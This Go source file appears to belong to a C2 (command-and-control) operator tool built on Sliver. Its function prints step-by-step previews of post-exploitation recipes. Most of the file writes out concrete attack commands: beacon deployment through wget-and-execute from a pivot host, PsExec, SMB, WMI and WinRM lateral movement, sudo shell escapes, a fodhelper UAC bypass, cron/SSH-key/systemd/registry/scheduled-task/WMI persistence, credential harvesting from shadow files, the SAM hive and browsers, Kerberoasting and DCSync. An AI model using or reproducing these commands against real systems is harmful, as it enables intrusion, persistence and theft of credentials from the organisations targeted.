package app

import (
	"fmt"
	"strings"
)

// ScriptPreview formats and returns the exact steps/commands for a recipe without executing them.
func (a *App) ScriptPreview(sessionID, method string, params map[string]string) ScriptResult {
	lang := a.currentLanguage()
	if params == nil {
		params = map[string]string{}
	}
	get := func(key, def string) string {
		if val, ok := params[key]; ok && val != "" {
			return val
		}
		return def
	}

	shortID := sessionID
	if len(shortID) > 8 {
		shortID = shortID[:8]
	}

	var sb strings.Builder
	fmt.Fprintf(&sb, "=== PREVIEW / DRY-RUN: %s ===\n", method)
	fmt.Fprintf(&sb, "[Pivot Session]: %s\n\n", shortID)

	switch method {
	case "ScriptSpawnLocal":
		osTarget := get("targetOS", "windows")
		arch := get("arch", "amd64")
		prof := get("profileName", "my-profile")
		remotePath := "/tmp/.spawn_123456"
		if osTarget == "windows" {
			remotePath = `C:\Windows\Temp\spawn_123456.exe`
		}
		sb.WriteString("Step 1: Check active listeners matching profile '" + prof + "'\n")
		sb.WriteString("Step 2: Generate beacon implant (OS: " + osTarget + ", Arch: " + arch + ", Profile: " + prof + ")\n")
		sb.WriteString("Step 3: Upload implant to pivot: " + remotePath + "\n")
		if osTarget != "windows" {
			sb.WriteString("Step 4: Chmod 0755 " + remotePath + "\n")
		}
		sb.WriteString("Step 5: Execute on pivot session: " + remotePath + "\n")
		sb.WriteString("Step 6: Poll sessions/beacons (12s) to confirm new agent check-in\n")

	case "ScriptSSHDeploy":
		host := get("targetHost", "192.168.50.20")
		port := get("targetPort", "22")
		user := get("user", "root")
		beacon := get("beaconPath", "/tmp/pivot-beacon")
		sb.WriteString("Step 1: Read local beacon file: " + beacon + "\n")
		sb.WriteString("Step 2: Upload to pivot session: /tmp/.deploy_XXXXX\n")
		sb.WriteString("Step 3: Chmod 0755 /tmp/.deploy_XXXXX\n")
		sb.WriteString("Step 4: Start background HTTP server on pivot: cd /tmp && python3 -m http.server <random_port> &\n")
		fmt.Fprintf(&sb, "Step 5: SSH to %s@%s:%s from pivot and execute:\n", user, host, port)
		sb.WriteString("  wget -q http://<pivot_lan_ip>:<random_port>/<beacon_file> -O /tmp/.deploy_YYYYY && chmod +x /tmp/.deploy_YYYYY && /tmp/.deploy_YYYYY &\n")

	case "ScriptSpawnLinux":
		host := get("targetHost", "192.168.50.20")
		port := get("targetPort", "22")
		user := get("user", "root")
		c2 := get("listenerURL", "mtls://10.10.10.1:8443")
		sb.WriteString("Step 1: Verify listener running for C2: " + c2 + "\n")
		sb.WriteString("Step 2: Generate fresh Linux amd64 beacon for C2: " + c2 + "\n")
		sb.WriteString("Step 3: Upload to pivot session: /tmp/.spawn_XXXXX\n")
		sb.WriteString("Step 4: Start background HTTP server on pivot: cd /tmp && python3 -m http.server <random_port> &\n")
		fmt.Fprintf(&sb, "Step 5: SSH to %s@%s:%s from pivot and execute:\n", user, host, port)
		sb.WriteString("  wget -q http://<pivot_lan_ip>:<random_port>/<implant_name> -O /tmp/.spawn_YYYYY && chmod +x /tmp/.spawn_YYYYY && /tmp/.spawn_YYYYY &\n")

	case "ScriptSSHExecSimple":
		host := get("targetHost", "192.168.50.20")
		port := get("targetPort", "22")
		user := get("user", "root")
		cmd := get("command", "id")
		fmt.Fprintf(&sb, "SSH to %s@%s:%s and execute command:\n  %s\n", user, host, port, cmd)

	case "ScriptSSHCheck":
		host := get("targetHost", "192.168.50.20")
		port := get("targetPort", "22")
		user := get("user", "root")
		fmt.Fprintf(&sb, "SSH to %s@%s:%s and execute test command:\n  id\n", user, host, port)

	case "ScriptSpawnWindows":
		host := get("targetHost", "192.168.50.20")
		user := get("user", "Administrator")
		c2 := get("listenerURL", "mtls://10.10.10.1:8443")
		sb.WriteString("Step 1: Verify listener running for C2: " + c2 + "\n")
		sb.WriteString("Step 2: Generate fresh Windows amd64 beacon for C2: " + c2 + "\n")
		sb.WriteString("Step 3: Upload to pivot session: C:\\Windows\\Temp\\spawn_XXXXX.exe\n")
		fmt.Fprintf(&sb, "Step 4: Execute on pivot to deploy via PsExec to %s:\n", host)
		fmt.Fprintf(&sb, "  net use \\\\%s\\C$ \"<password>\" /user:%s &\n", host, user)
		fmt.Fprintf(&sb, "  copy /Y \"C:\\Windows\\Temp\\spawn_XXXXX.exe\" \"\\\\%s\\C$\\Windows\\Temp\\spawn_XXXXX.exe\" &\n", host)
		fmt.Fprintf(&sb, "  sc \\\\%s create SvcXXXX binpath= \"C:\\Windows\\Temp\\spawn_XXXXX.exe\" start= demand &\n", host)
		fmt.Fprintf(&sb, "  sc \\\\%s start SvcXXXX\n", host)

	case "ScriptPsExec":
		host := get("targetHost", "192.168.50.20")
		user := get("user", "Administrator")
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot to deploy via PsExec to %s:\n", host)
		fmt.Fprintf(&sb, "  net use \\\\%s\\C$ /user:%s \"<password>\" &\n", host, user)
		fmt.Fprintf(&sb, "  copy /Y \"%s\" \\\\%s\\C$\\Windows\\Temp\\svc.exe &\n", beacon, host)
		fmt.Fprintf(&sb, "  sc \\\\%s create SliverSvc binpath= \"C:\\Windows\\Temp\\svc.exe\" start= auto &\n", host)
		fmt.Fprintf(&sb, "  sc \\\\%s start SliverSvc\n", host)

	case "ScriptWMIExec":
		host := get("targetHost", "192.168.50.20")
		user := get("user", "Administrator")
		cmd := get("command", "whoami")
		fmt.Fprintf(&sb, "Execute on pivot via WMI on %s:\n", host)
		fmt.Fprintf(&sb, "  wmic /node:\"%s\" /user:\"%s\" /password:\"<password>\" process call create \"%s\"\n", host, user, cmd)

	case "ScriptWinRMExec":
		host := get("targetHost", "192.168.50.20")
		user := get("user", "Administrator")
		cmd := get("command", "whoami; hostname")
		fmt.Fprintf(&sb, "Execute on pivot via WinRM (PowerShell Remoting) on %s:\n", host)
		fmt.Fprintf(&sb, "  powershell -ExecutionPolicy Bypass -Command \"$sec = ConvertTo-SecureString '<pass>' -AsPlainText -Force; $cred = New-Object System.Management.Automation.PSCredential('%s', $sec); Invoke-Command -ComputerName '%s' -Credential $cred -ScriptBlock { %s }\"\n", user, host, cmd)

	case "ScriptSCDeploy":
		host := get("targetHost", "192.168.50.20")
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot to create and start remote service on %s:\n", host)
		fmt.Fprintf(&sb, "  sc \\\\%s create SvcXXXX binpath= \"%s\" start= auto &\n", host, beacon)
		fmt.Fprintf(&sb, "  sc \\\\%s start SvcXXXX\n", host)

	case "ScriptSMBUploadExec":
		host := get("targetHost", "192.168.50.20")
		user := get("user", "Administrator")
		beacon := get("beaconPath", `C:\Windows\Temp\update.exe`)
		fmt.Fprintf(&sb, "Execute on pivot to upload via SMB and execute on %s:\n", host)
		fmt.Fprintf(&sb, "  net use \\\\%s\\C$ \"<password>\" /user:%s &\n", host, user)
		fmt.Fprintf(&sb, "  copy /Y \"%s\" \"\\\\%s\\C$\\Windows\\Temp\\update.exe\" &\n", beacon, host)
		fmt.Fprintf(&sb, "  wmic /node:\"%s\" /user:\"%s\" /password:\"<password>\" process call create \"C:\\Windows\\Temp\\update.exe\"\n", host, user)

	case "ScriptPrivescCheck":
		sb.WriteString("Execute Linux privilege escalation check commands on pivot session:\n")
		sb.WriteString("  echo '=== Current User ===' && id ;\n")
		sb.WriteString("  echo '=== Sudo Permissions ===' && sudo -l 2>/dev/null || echo 'no sudo' ;\n")
		sb.WriteString("  echo '=== SUID Binaries ===' && find / -perm -u=s -type f 2>/dev/null | head -20 ;\n")
		sb.WriteString("  echo '=== Writable /etc/crontab ===' && ls -la /etc/crontab 2>/dev/null ;\n")
		sb.WriteString("  echo '=== World-writable dirs ===' && find / -writable -type d 2>/dev/null | grep -v proc | head -10\n")

	case "ScriptSudoExploit":
		m := get("method", "find")
		var cmd string
		switch m {
		case "find":
			cmd = "sudo find / -exec /bin/bash -p \\; -quit"
		case "vim":
			cmd = "sudo vim -c ':!/bin/bash' -c ':q!'"
		case "awk":
			cmd = "sudo awk 'BEGIN {system(\"/bin/bash\")}'"
		}
		fmt.Fprintf(&sb, "Execute sudo exploit (%s) on pivot session:\n  %s -c 'id && whoami'\n", m, cmd)

	case "ScriptWinPrivescCheck":
		sb.WriteString("Execute Windows privilege escalation checks on pivot session:\n")
		sb.WriteString("  whoami /priv &\n")
		sb.WriteString("  reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated &\n")
		sb.WriteString("  wmic service get name,pathname,startmode &\n")
		sb.WriteString("  sc query state= all &\n")
		sb.WriteString("  reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultPassword &\n")
		sb.WriteString("  schtasks /query /fo LIST /v\n")

	case "ScriptTokenImpersonate":
		user := get("targetUser", "")
		if user == "" {
			sb.WriteString("Execute query on pivot session:\n  whoami /all & tasklist /V\n")
		} else {
			fmt.Fprintf(&sb, "RPC Impersonate user on pivot session:\n  Username: %s\n", user)
		}

	case "ScriptGetSystem":
		prof := get("profile", "my-profile")
		fmt.Fprintf(&sb, "RPC GetSystem on pivot session:\n  HostingProcess: spoolsv.exe\n  Implant Profile: %s\n", prof)

	case "ScriptUACBypass":
		path := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		sb.WriteString("Execute UAC Bypass commands (fodhelper method) on pivot session:\n")
		fmt.Fprintf(&sb, "  reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /d \"%s\" /f &\n", path)
		sb.WriteString("  reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /t REG_SZ /d \"\" /f &\n")
		sb.WriteString("  start fodhelper.exe &\n")
		sb.WriteString("  reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f\n")

	case "ScriptPersistCron":
		cron := get("cronLine", "*/10 * * * * root /tmp/.svc")
		fmt.Fprintf(&sb, "Execute on pivot session to add cron persistence:\n  echo '%s' >> /etc/crontab && echo 'Cron added'\n", cron)

	case "ScriptPersistSSHKey":
		key := get("pubKey", "ssh-rsa AAAA...")
		user := get("targetUser", "root")
		home := "/root"
		if user != "root" {
			home = "/home/" + user
		}
		fmt.Fprintf(&sb, "Execute on pivot session to inject SSH key for %s:\n  mkdir -p %s/.ssh && echo '%s' >> %s/.ssh/authorized_keys && chmod 600 %s/.ssh/authorized_keys\n", user, home, key, home, home)

	case "ScriptPersistSystemd":
		svc := get("serviceName", "system-update")
		exec := get("execPath", "/tmp/.svc")
		fmt.Fprintf(&sb, "Execute on pivot session to create systemd service '%s':\n", svc)
		fmt.Fprintf(&sb, "  Create /etc/systemd/system/%s.service (ExecStart=%s)\n", svc, exec)
		fmt.Fprintf(&sb, "  systemctl daemon-reload && systemctl enable %s\n", svc)

	case "ScriptPersistRegRun":
		name := get("name", "SecurityUpdate")
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot session to add Registry Run key:\n  reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"%s\" /t REG_SZ /d \"%s\" /f\n", name, beacon)

	case "ScriptPersistSchedTask":
		task := get("taskName", `\Microsoft\Windows\Maintenance\SecurityUpdate`)
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot session to create scheduled task:\n  schtasks /create /tn \"%s\" /tr \"%s\" /sc onlogon /ru SYSTEM /f\n", task, beacon)

	case "ScriptPersistService":
		svc := get("svcName", "WinUpdateSvc")
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot session to install Windows service '%s':\n", svc)
		fmt.Fprintf(&sb, "  sc create %s binpath= \"%s\" start= auto &\n", svc, beacon)
		fmt.Fprintf(&sb, "  sc description %s \"Windows Update Service\" &\n", svc)
		fmt.Fprintf(&sb, "  sc start %s\n", svc)

	case "ScriptPersistWMI":
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		sb.WriteString("Execute PowerShell WMI Event Subscription persistence on pivot session:\n")
		fmt.Fprintf(&sb, "  Set-WmiInstance __EventFilter ('SliverFilter') & Set-WmiInstance CommandLineEventConsumer ('SliverConsumer' -> '%s') & Set-WmiInstance __FilterToConsumerBinding\n", beacon)

	case "ScriptPersistStartup":
		beacon := get("beaconPath", `C:\Windows\Temp\svc.exe`)
		fmt.Fprintf(&sb, "Execute on pivot session to drop beacon in Startup folder:\n  copy /Y \"%s\" \"C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.exe\"\n", beacon)

	case "ScriptHarvestCreds":
		sb.WriteString("Execute Linux credential harvest on pivot session:\n")
		sb.WriteString("  Search /etc/shadow, id_rsa, id_ed25519, .bash_history, .env, .conf, .git-credentials, .aws/credentials\n")
		sb.WriteString("  [Loot Routing Enabled]: Harvested output will automatically be stored in Teamserver Loot as 'harvest-linux-XXXX.txt'\n")

	case "ScriptWinHarvestCreds":
		sb.WriteString("Execute Windows credential harvest on pivot session:\n")
		sb.WriteString("  cmdkey /list, SAM/SYSTEM hive save to C:\\Windows\\Temp\\*.bak, netsh wlan, AutoLogon, DPAPI master keys, Chrome Login Data, unattend.xml\n")
		sb.WriteString("  [Loot Routing Enabled]: Harvested output will automatically be stored in Teamserver Loot as 'harvest-windows-XXXX.txt'\n")

	case "ScriptKerberoast":
		sb.WriteString("Execute Kerberoasting PowerShell script on pivot session:\n")
		sb.WriteString("  Query AD SPNs and request Kerberos TGS tickets for offline cracking\n")
		sb.WriteString("  [Loot Routing Enabled]: Harvested tickets/output will automatically be stored in Teamserver Loot as 'kerberoast-XXXX.txt'\n")

	case "ScriptDCSync":
		sb.WriteString("Execute DCSync guidance / domain controller check on pivot session:\n")
		sb.WriteString("  Check Domain Controller accessibility and print mimikatz/secretsdump commands\n")
		sb.WriteString("  [Loot Routing Enabled]: Output will automatically be stored in Teamserver Loot as 'dcsync-XXXX.txt'\n")

	case "ScriptNetworkScan":
		subnet := get("subnet", "192.168.50")
		ports := get("ports", "22 80 443 445 3306 2375 3000 8080")
		fmt.Fprintf(&sb, "Execute Bash /dev/tcp port scan on pivot session:\n  Subnet: %s.1-254\n  Ports: %s\n", subnet, ports)

	case "ScriptADEnum":
		sb.WriteString("Execute Active Directory enumeration checks on pivot session:\n")
		sb.WriteString("  USERDOMAIN, net group \"Domain Admins\", net user /domain, net group \"Domain Computers\", nltest /domain_trusts, gpresult, setspn\n")

	case "ScriptWinLocalEnum":
		sb.WriteString("Execute local Windows enumeration checks on pivot session:\n")
		sb.WriteString("  systeminfo, whoami /all, net localgroup Administrators, ipconfig /all, netstat -ano, net start, AntiVirusProduct, firewall\n")

	default:
		return ScriptResult{Error: localizedText(lang, "Unknown script: ", "未知脚本：") + method}
	}

	return ScriptResult{
		Success: true,
		Output:  localizeScriptPreview(lang, sb.String()),
	}
}
